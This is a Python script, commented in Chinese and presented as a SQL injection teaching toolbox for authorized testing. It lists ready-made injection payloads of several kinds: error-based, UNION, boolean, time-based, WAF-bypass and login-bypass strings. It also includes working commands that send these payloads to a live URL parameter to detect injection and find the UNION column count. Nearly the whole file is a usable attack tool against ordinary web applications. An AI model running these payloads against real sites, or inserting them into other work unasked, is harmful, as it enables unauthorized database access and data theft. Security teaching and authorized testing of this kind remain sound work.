#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""SQL 注入教学工具箱（配套 web/sql-injection-*.md）

功能：
  payloads   按类型生成注入 payload（报错/联合/布尔/时间/WAF绕过）
  check      对 GET 参数做基础注入检测（对比 ' 与 1=1/1=2 响应差异）
  union-cols 探测 UNION SELECT 的列数（ORDER BY 折半法）

仅用于授权测试。纯标准库，无需安装依赖。
"""
import argparse
import urllib.request
import urllib.error
import urllib.parse
import sys
import time

PAYLOADS = {
    "error": [
        "'",
        "\"",
        "')",
        "' and extractvalue(1,concat(0x7e,version()))-- ",
        "' and updatexml(1,concat(0x7e,(select user()))),1)-- ",
    ],
    "union": [
        "' order by {N}-- ",
        "' union select 1,2,3-- ",
        "' union select 1,group_concat(table_name),3 from information_schema.tables where table_schema=database()-- ",
    ],
    "bool": [
        "' and 1=1-- ",
        "' and 1=2-- ",
        "' and ascii(substr((select database()),1,1))>96-- ",
    ],
    "time": [
        "' and sleep(5)-- ",
        "'; waitfor delay '0:0:5'-- ",
        "' and pg_sleep(5)-- ",
    ],
    "waf": [
        "' /*!50000union*/ /*!50000select*/ 1,2,3-- ",
        "' un/**/ion se/**/lect 1,2,3-- ",
        "%27%20union%20select%201,2,3--%20",
        "' UNION/**/SELECT 1,2,3-- ",
        "') or ('1'='1",
    ],
    "login": [
        "admin' or 1=1-- ",
        "' or '1'='1",
        "admin'-- ",
        "' or 1=1#",
    ],
}


def get(url: str, timeout: int = 8):
    """发起 GET 请求，返回 (状态码, 响应体长度, 响应文本)。"""
    try:
        with urllib.request.urlopen(url, timeout=timeout) as r:
            body = r.read().decode("utf-8", "replace")
            return r.status, len(body), body
    except urllib.error.HTTPError as e:
        body = e.read().decode("utf-8", "replace")
        return e.code, len(body), body
    except Exception as e:
        return 0, 0, str(e)


def build_url(url: str, param: str, value: str) -> str:
    """把 param 的值替换为 value，其余参数保持不变。"""
    parts = urllib.parse.urlsplit(url)
    query = dict(urllib.parse.parse_qsl(parts.query, keep_blank_values=True))
    query[param] = value
    return urllib.parse.urlunsplit(parts._replace(query=urllib.parse.urlencode(query)))


def cmd_payloads(args):
    kinds = [args.kind] if args.kind else list(PAYLOADS)
    for kind in kinds:
        print(f"\n== {kind} ==")
        for p in PAYLOADS[kind]:
            print(f"  {p}")


def cmd_check(args):
    """基础检测：正常值 / 单引号 / 恒真 / 恒假，比较响应长度。"""
    base_len = None
    print(f"[*] 目标: {args.url}  参数: {args.param}\n")
    tests = [
        ("基线原值", args.value),
        ("加单引号", args.value + "'"),
        ("恒真 1=1", args.value + "' and 1=1-- "),
        ("恒假 1=2", args.value + "' and 1=2-- "),
    ]
    for name, val in tests:
        target = build_url(args.url, args.param, val)
        status, length, body = get(target)
        flag = ""
        if name == "基线原值":
            base_len = length
        elif base_len is not None and abs(length - base_len) > 10:
            flag = "  ← 响应长度变化，值得关注"
        print(f"  {name:10s} HTTP {status}  长度 {length}{flag}")
    print("\n[!] 判定要点：恒真与恒假的响应要有肉眼可见的差异（长度/内容），")
    print("    且加单引号通常会触发报错——三者组合起来才算可疑，单看一个不算。")


def cmd_union_cols(args):
    """ORDER BY 折半探测列数：列数 N 时正常、N+1 时通常报错。"""
    lo, hi = 1, args.max_cols
    last_ok = 0
    while lo <= hi:
        mid = (lo + hi) // 2
        target = build_url(args.url, args.param, f"{args.value}' order by {mid}-- ")
        status, length, _ = get(target)
        ok = status == 200 and "error" not in _.lower() and "syntax" not in _.lower()
        print(f"  order by {mid:2d} -> HTTP {status} 长度 {length}  {'正常' if ok else '报错'}")
        if ok:
            last_ok = mid
            lo = mid + 1
        else:
            hi = mid - 1
    print(f"\n[+] 推测列数 ≈ {last_ok}，下一步: ' union select 1,2,...,{last_ok}-- ")


def main():
    ap = argparse.ArgumentParser(description="SQL 注入教学工具箱（仅授权测试）")
    sub = ap.add_subparsers(dest="cmd", required=True)

    p1 = sub.add_parser("payloads", help="列出注入 payload")
    p1.add_argument("-k", "--kind", choices=list(PAYLOADS), help="只看某一类")
    p1.set_defaults(func=cmd_payloads)

    p2 = sub.add_parser("check", help="GET 参数基础注入检测")
    p2.add_argument("-u", "--url", required=True)
    p2.add_argument("-p", "--param", required=True)
    p2.add_argument("-v", "--value", default="1", help="参数原值，默认 1")
    p2.set_defaults(func=cmd_check)

    p3 = sub.add_parser("union-cols", help="探测 UNION 列数")
    p3.add_argument("-u", "--url", required=True)
    p3.add_argument("-p", "--param", required=True)
    p3.add_argument("-v", "--value", default="1")
    p3.add_argument("--max-cols", type=int, default=30)
    p3.set_defaults(func=cmd_union_cols)

    args = ap.parse_args()
    args.func(args)


if __name__ == "__main__":
    main()
